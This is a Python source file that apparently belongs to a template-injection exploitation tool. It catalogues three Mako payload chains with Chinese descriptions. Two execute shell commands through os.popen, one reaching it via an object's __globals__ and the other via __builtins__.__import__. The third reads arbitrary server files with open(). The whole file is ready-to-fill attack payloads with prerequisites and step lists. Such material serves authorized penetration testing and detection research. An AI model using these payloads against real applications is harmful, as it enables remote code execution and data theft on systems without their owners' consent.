"""Mako object-chain skeletons."""

from __future__ import annotations

from .base import chain

CHAINS = (
    chain(
        id="mako-module-globals",
        engine="mako",
        name="Mako 对象→__init__→__globals__→os",
        category="rce",
        chain_skeleton="${ {OBJ}.__init__.__globals__['os'].popen('{CMD}').read() }",
        entry_object="{OBJ}（self / context / request 等模板对象）",
        steps=(
            "选择上下文中可访问的对象 {OBJ}",
            "经 __init__.__globals__ 取模块全局命名空间",
            "从键 'os' 取模块并调用 popen('{CMD}').read()",
        ),
        engine_version="Mako 1.x；Python 3.x",
        prerequisites=("Mako 模板源可控并进入求值", "{OBJ} 暴露可链式访问的 __init__/__globals__", "模板命名空间允许 os"),
        limitations="对象可用性取决于应用传给模板的命名空间；Python 版本、模块结构与 Mako 编译选项会影响。",
        placeholder_names=("OBJ", "CMD"),
        risk_note="Mako 直接编译 Python，对象链可达性取决于模板变量与 Python 版本；{OBJ} 需按环境选择。",
    ),
    chain(
        id="mako-builtins-import",
        engine="mako",
        name="Mako 内置 __import__ 调用",
        category="rce",
        chain_skeleton="${ __builtins__.__import__('os').popen('{CMD}').read() }",
        entry_object="__builtins__（模板全局内置命名空间）",
        steps=(
            "在 Mako 表达式中访问 __builtins__",
            "调用 __import__('os') 导入 os",
            "popen('{CMD}').read()",
        ),
        engine_version="Mako 1.x；Python 3.x",
        prerequisites=("__builtins__ 在表达式命名空间中可见", "未限制 import 与 subprocess/os"),
        limitations="部分应用会移除或替换 __builtins__；Python 3 中其类型可能是 dict/module，具体需核对。",
        placeholder_names=("CMD",),
        risk_note="依赖 __builtins__ 可见；模板命名空间清理或沙箱会阻断。",
    ),
    chain(
        id="mako-file-read",
        engine="mako",
        name="Mako 内置 open 文件读取占位",
        category="file_read",
        chain_skeleton="${ open('{FILE}').read() }",
        entry_object="open（Python 内建）",
        steps=(
            "在 Mako 表达式中调用 open('{FILE}') 占位",
            "read() 读取内容并作为输出",
        ),
        engine_version="Mako 1.x；Python 3.x",
        prerequisites=("Python 内建 open 可访问", "进程权限允许读取 {FILE}"),
        limitations="受文件权限、编码、沙箱与模板命名空间限制。",
        placeholder_names=("FILE",),
        risk_note="文件路径占位需用户替换；内建 open 被移除时不可用。",
    ),
)

__all__ = ["CHAINS"]
